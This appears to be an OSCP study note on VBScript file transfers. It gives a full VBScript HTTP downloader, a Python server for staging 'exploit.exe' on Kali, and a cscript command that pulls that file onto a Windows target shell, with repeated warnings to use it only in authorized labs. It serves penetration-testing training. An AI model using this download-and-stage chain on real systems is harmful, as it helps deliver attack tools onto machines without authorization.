---
title: "VBScript Transfers — OSCP Study Summary"
clip: pwk-079
tags:
  - oscp/pwk-video
  - oscp/vbscript-transfers
---
# VBScript Transfers — OSCP Study Summary

[← FTP Transfers](078%20-%20FTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Powershell Transfers →](080%20-%20Powershell%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)

**Search tags:** #oscp/clip/pwk-079 #oscp/bok/information-gathering/active #oscp/vbscript-transfers

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- If an authorized Windows target has Windows Script Host and a usable HTTP COM component, the lesson’s VBScript downloader can fetch a file over HTTP without an interactive client.
- Invoke it with `cscript /nologo wget.vbs <URL> <LOCAL_FILE>`, then verify the saved file with `dir` and a size/hash check.
- The sample overwrites its destination and lacks robust error/TLS handling. Use it only in an authorized lab, inspect the script first, and confirm current rules permit it; file transfer is supporting practice, not a standalone BOK objective.

## Interpretation

- Argument one is the URL and argument two the destination filename; reversing them will not work.
- The script tries several Windows HTTP COM components, so availability depends on OS/configuration. A script can run but fail if none of those components work.
- `dir` confirms a file was written, not that its contents are intact or safe. Compare an expected hash when available before use.

## Exam workflow

1. Confirm Windows Script Host is available and script execution/HTTP transfer are permitted in the authorized lab.
2. Inspect the supplied `wget.vbs` source and confirm its destination behavior; it overwrites an existing file.
3. Ensure Kali serves the intended file over HTTP and is reachable from the target.
4. Run `cscript /nologo wget.vbs http://192.0.2.10/exploit.exe exploit.exe` from the target shell.
5. Check `dir exploit.exe` and verify expected size/hash before use. If absent or incorrect, inspect network reachability, URL/path, and script errors.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Save this script as `wget.vbs` on the authorized Windows lab target. It follows the lesson’s HTTP COM fallback sequence and overwrites the destination file:

```vbscript
strURL = WScript.Arguments.Item(0)
strFile = WScript.Arguments.Item(1)

Dim http, stream
Set http = Nothing
On Error Resume Next
Set http = CreateObject("WinHttp.WinHttpRequest.5.1")
If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest")
If http Is Nothing Then Set http = CreateObject("MSXML2.ServerXMLHTTP")
If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP")
On Error GoTo 0
If http Is Nothing Then
    WScript.Echo "No supported HTTP COM component is available."
    WScript.Quit 1
End If

http.Open "GET", strURL, False
http.Send
If http.Status < 200 Or http.Status >= 300 Then
    WScript.Echo "HTTP request failed: " & http.Status
    WScript.Quit 1
End If

Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write http.ResponseBody
stream.SaveToFile strFile, 2
stream.Close
Set stream = Nothing
Set http = Nothing
```

Supplemental isolated-lab HTTP server setup on Kali (stage only the authorized file):

```bash
mkdir -p /tmp/http-root
cp ./exploit.exe /tmp/http-root/
python3 -m http.server 8000 --directory /tmp/http-root
```

After placing the script on Windows, run:

```cmd
cscript /nologo wget.vbs http://192.0.2.10:8000/exploit.exe exploit.exe
dir exploit.exe
```

Replace the documentation IP with the reachable lab HTTP server. The lesson reports 28,672 bytes for its sample; that is not an expected size for another file. This version writes the response as binary through `ADODB.Stream`, checks for a successful HTTP status, and overwrites an existing destination. Verify size and, when available, compare SHA-256:

```cmd
certutil -hashfile exploit.exe SHA256
```

The example uses plain HTTP and has no TLS validation; use only in a controlled authorized lab and check current exam rules before use.


## References

- [Microsoft Windows Script Host overview](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cscript)
- [OffSec Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← FTP Transfers](078%20-%20FTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Powershell Transfers →](080%20-%20Powershell%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)
